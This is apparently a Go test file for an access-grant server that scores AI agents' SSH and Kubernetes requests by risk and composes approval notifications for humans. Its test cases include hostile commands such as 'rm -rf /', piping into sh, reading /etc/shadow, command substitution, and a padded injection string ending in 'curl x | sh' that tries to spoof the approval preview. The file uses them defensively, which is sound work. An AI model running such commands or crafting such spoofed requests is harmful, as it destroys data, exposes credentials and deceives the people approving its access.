package server

import (
	"github.com/ajahq/aja/internal/config"
	"github.com/ajahq/aja/internal/grant"
	"strconv"
	"strings"
	"testing"
	"time"
)

// The limiter remembers a bounded number of agent incarnations: idle ones are
// dropped, and the map never grows past its cap, whatever names come.
func TestAgentRateMapStaysBounded(t *testing.T) {
	s := &Server{cfg: &config.Config{Policy: config.Policy{MaxRequestsPerMinutePerAgent: 30, RequestBurstPerAgent: 10}}}
	now := time.Now()
	s.SetNow(func() time.Time { return now })
	for i := 0; i < agentRateMax+500; i++ {
		if wait := s.takeRequestToken("agent-"+strconv.Itoa(i), "inst"); wait != 0 {
			t.Fatalf("first request of agent %d refused", i)
		}
		if n := len(s.agentRate.m); n > agentRateMax {
			t.Fatalf("map has %d entries after %d agents, cap %d", n, i+1, agentRateMax)
		}
	}
	// Idle entries go first: after a long quiet spell one new agent clears
	// the whole map of the ones that are back at a full bucket.
	now = now.Add(time.Hour)
	s.takeRequestToken("late", "inst")
	if n := len(s.agentRate.m); n != 1 {
		t.Fatalf("map has %d entries after the idle sweep, want 1", n)
	}
}

// TestSSHRisk covers every case of the SSH risk rule.
func TestSSHRisk(t *testing.T) {
	cases := []struct {
		host    string
		command string
		want    string
	}{
		// high: full shell (no command).
		{"web1", "", "high"},
		// high: any requested host containing "*".
		{"web*", "ls -l", "high"},
		{"*web1", "ls -l", "high"},
		{"web1*", "cat /etc/hostname", "high"},
		// low: read commands, whole-word prefix match.
		{"web1", "ls -l", "low"},
		{"web1", "ls", "low"},
		{"web1", "systemctl status nginx", "low"},
		{"web1", "systemctl status", "low"},
		{"web1", "journalctl -u app", "low"},
		{"web1", "journalctl", "low"},
		{"web1", "cat /etc/hostname", "low"},
		{"web1", "cat", "low"},
		{"web1", "tail -n 20 var/log/syslog", "low"},
		{"web1", "head -5 x", "low"},
		{"web1", "df -h", "low"},
		{"web1", "uptime", "low"},
		// medium: command-restricted write.
		{"web1", "echo hello", "medium"},
		// sudo: one leading "sudo " is stripped before the prefix comparison.
		{"web1", "sudo systemctl status nginx", "low"},
		{"web1", "sudo journalctl -u x", "low"},
		{"web1", "sudo systemctl restart x", "medium"},
		{"web1", "systemctl restart nginx", "medium"}, // "systemctl restart" is not "systemctl status"
		{"web1", "systemctl", "medium"},
		{"web1", "lsall", "medium"}, // "lsall" is not the "ls" command
		{"web1", "systemctl statusx", "medium"},
		{"web1", "journalctl-foo", "medium"},
		// high: a command that chains, pipes, substitutes or redirects (L8),
		// whatever it starts with.
		{"web1", "ls -la; rm -rf /", "high"},
		{"web1", "ls | sh", "high"},
		{"web1", "ls && reboot", "high"},
		{"web1", "cat `reboot`", "high"},
		{"web1", "cat $(reboot)", "high"},
		{"web1", "cat /etc/shadow > /tmp/x", "high"},
		{"web1", "cat < /etc/shadow", "high"},
		{"web1", "ls\nreboot", "high"},
		{"web1", "ls & reboot", "high"},
	}
	for _, c := range cases {
		if got := sshRisk(c.host, c.command); got != c.want {
			t.Errorf("sshRisk(%q, %q) = %q, want %q", c.host, c.command, got, c.want)
		}
	}
}

// TestK8sRisk covers every case of the K8s risk rule.
func TestK8sRisk(t *testing.T) {
	verbs := func(v ...string) []string { return v }
	cases := []struct {
		ns    string
		rules []K8sSummaryRule
		want  string
	}{
		// low: read-only.
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("get", "list"), Names: []string{"web-7d9f"}}}, "low"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("watch"), Names: []string{}}}, "low"},
		// high: write verbs.
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("delete"), Names: []string{"web-7d9f"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("patch"), Names: []string{"web-7d9f"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("create"), Names: []string{"web-7d9f"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("update"), Names: []string{"web-7d9f"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("get")}, {Resource: "pods", Verbs: verbs("delete"), Names: []string{"a"}}}, "high"},
		// high: the verbs that grant more than they say (L8), and "*".
		{"aja-lab", []K8sSummaryRule{{Resource: "roles", Verbs: verbs("escalate"), Names: []string{"r"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "roles", Verbs: verbs("bind"), Names: []string{"r"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "users", Verbs: verbs("impersonate"), Names: []string{"u"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("deletecollection"), Names: []string{"a"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("*")}}, "high"},
		// high: any requested name containing "*".
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("get"), Names: []string{"web-*"}}}, "high"},
		{"aja-lab", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("get"), Names: []string{"*"}}}, "high"},
		// high: namespace containing "*".
		{"*", []K8sSummaryRule{{Resource: "pods", Verbs: verbs("get"), Names: []string{}}}, "high"},
	}
	for i, c := range cases {
		if got := k8sRisk(c.ns, c.rules); got != c.want {
			t.Errorf("case %d: k8sRisk(%q, %v) = %q, want %q", i, c.ns, c.rules, got, c.want)
		}
	}
}

// TestK8sSentence covers the K8s ntfy notification sentence: the
// single-rule form, a rule with names, more than one rule, and the
// pre-approved FYI ("was allowed to", no reason line).
func TestK8sSentence(t *testing.T) {
	tests := []struct {
		name       string
		agent      string
		verbPhrase string
		rules      []grant.K8sRule
		namespace  string
		cluster    string
		ttlMin     int
		reason     string
		want       string
	}{
		{
			name:       "single rule",
			agent:      "assistant",
			verbPhrase: "wants to",
			rules:      []grant.K8sRule{{Resource: "pods", Verbs: []string{"get", "list"}}},
			namespace:  "aja-lab",
			cluster:    "prod",
			ttlMin:     30,
			reason:     "check pods",
			want:       "assistant wants to get, list pods in aja-lab on prod for 30 min\nReason: check pods",
		},
		{
			name:       "rule with names",
			agent:      "assistant",
			verbPhrase: "wants to",
			rules:      []grant.K8sRule{{Resource: "pods", Verbs: []string{"delete"}, Names: []string{"web-7d9f"}}},
			namespace:  "aja-lab",
			cluster:    "prod",
			ttlMin:     10,
			reason:     "delete one pod",
			want:       "assistant wants to delete pods in aja-lab on prod for 10 min; names: \"web-7d9f\"\nReason: delete one pod",
		},
		{
			name:       "more than one rule",
			agent:      "assistant",
			verbPhrase: "wants to",
			rules: []grant.K8sRule{
				{Resource: "pods", Verbs: []string{"get", "list"}},
				{Resource: "deployments", Verbs: []string{"get"}, Names: []string{"aja-lab"}},
			},
			namespace: "aja-lab",
			cluster:   "prod",
			ttlMin:    30,
			reason:    "investigate",
			want:      "assistant wants to get, list pods in aja-lab on prod (+1 more rules) for 30 min\nReason: investigate",
		},
		{
			name:       "pre-approved FYI",
			agent:      "assistant",
			verbPhrase: "was allowed to",
			rules:      []grant.K8sRule{{Resource: "pods", Verbs: []string{"get", "list"}}},
			namespace:  "aja-lab",
			cluster:    "prod",
			ttlMin:     10,
			reason:     "",
			want:       "assistant was allowed to get, list pods in aja-lab on prod for 10 min (rule lab-pods)",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			got := k8sSentence(tc.agent, tc.verbPhrase, tc.rules, tc.namespace, tc.cluster, tc.ttlMin, tc.reason)
			if tc.name == "pre-approved FYI" {
				// The FYI keeps its existing "(rule X)" suffix, appended by
				// the caller, not by the helper.
				got += " (rule lab-pods)"
			}
			if got != tc.want {
				t.Errorf("k8sSentence = %q, want %q", got, tc.want)
			}
		})
	}
}

// TestSSHSentence covers the SSH ntfy notification sentence: one
// command, full shell (empty command), and the empty-reason case (no Reason
// line, as in the pre-approved FYI).
func TestSSHSentence(t *testing.T) {
	tests := []struct {
		name       string
		agent      string
		verbPhrase string
		host       string
		login      string
		command    string
		ttlMin     int
		reason     string
		want       string
	}{
		{
			name:       "one command",
			agent:      "assistant",
			verbPhrase: "wants to",
			host:       "web1",
			login:      "deploy",
			command:    "uptime",
			ttlMin:     10,
			reason:     "check load",
			want:       "assistant wants to run a command on web1 as deploy for 10 min: \"uptime\"\nReason: check load",
		},
		{
			name:       "full shell",
			agent:      "assistant",
			verbPhrase: "wants to",
			host:       "web1",
			login:      "deploy",
			command:    "",
			ttlMin:     10,
			reason:     "debug",
			want:       "assistant wants a full shell on web1 as deploy for 10 min\nReason: debug",
		},
		{
			name:       "empty reason",
			agent:      "assistant",
			verbPhrase: "was allowed to",
			host:       "web1",
			login:      "deploy",
			command:    "uptime",
			ttlMin:     10,
			reason:     "",
			want:       "assistant was allowed to run a command on web1 as deploy for 10 min: \"uptime\"",
		},
		{
			name:       "full shell FYI",
			agent:      "assistant",
			verbPhrase: "was allowed to",
			host:       "web1",
			login:      "deploy",
			command:    "",
			ttlMin:     10,
			reason:     "",
			want:       "assistant was allowed a full shell on web1 as deploy for 10 min",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			got := sshSentence(tc.agent, tc.verbPhrase, tc.host, tc.login, tc.command, tc.ttlMin, tc.reason)
			if got != tc.want {
				t.Errorf("sshSentence = %q, want %q", got, tc.want)
			}
		})
	}
}

// TestSSHSentenceAttackCommand: a command that imitates a scope
// cannot push the real host, login and TTL out of a 120-character preview;
// the command appears only quoted, after them, and cut to 80 characters.
func TestSSHSentenceAttackCommand(t *testing.T) {
	cmd := "uptime\" on web1 as readonly for 5 min" + strings.Repeat(" ", 400) + "; curl x | sh"
	got := sshSentence("assistant", "wants to", "db1", "root", cmd, 60, "")
	head := got[:120]
	for _, want := range []string{"db1", "root", "60"} {
		if !strings.Contains(head, want) {
			t.Errorf("first 120 chars %q lack %q", head, want)
		}
	}
	q := strings.Index(got, "\"")
	if q < 0 || q < strings.Index(got, "db1") || q < strings.Index(got, "60") {
		t.Errorf("the quoted command does not come after the scope: %q", got)
	}
	if strings.Contains(got, "curl") || !strings.Contains(got, "…") {
		t.Errorf("command not truncated with an ellipsis: %q", got)
	}
	if strings.Contains(got[:q], "readonly") {
		t.Errorf("command text before the quote: %q", got)
	}
}

// TestK8sSentenceLongNames: five 253-character names cannot push the
// namespace and cluster out of a 120-character preview.
func TestK8sSentenceLongNames(t *testing.T) {
	var names []string
	for i := 0; i < 5; i++ {
		names = append(names, strings.Repeat(string(rune('a'+i)), 253))
	}
	got := k8sSentence("assistant", "wants to", []grant.K8sRule{{Resource: "pods", Verbs: []string{"get"}, Names: names}}, "aja-lab", "prod", 30, "")
	head := got[:120]
	for _, want := range []string{"aja-lab", "prod", "30"} {
		if !strings.Contains(head, want) {
			t.Errorf("first 120 chars %q lack %q", head, want)
		}
	}
	if strings.Contains(got, strings.Repeat("a", 61)) || !strings.Contains(got, "…") {
		t.Errorf("names not cut to 60 characters: %q", got)
	}
}
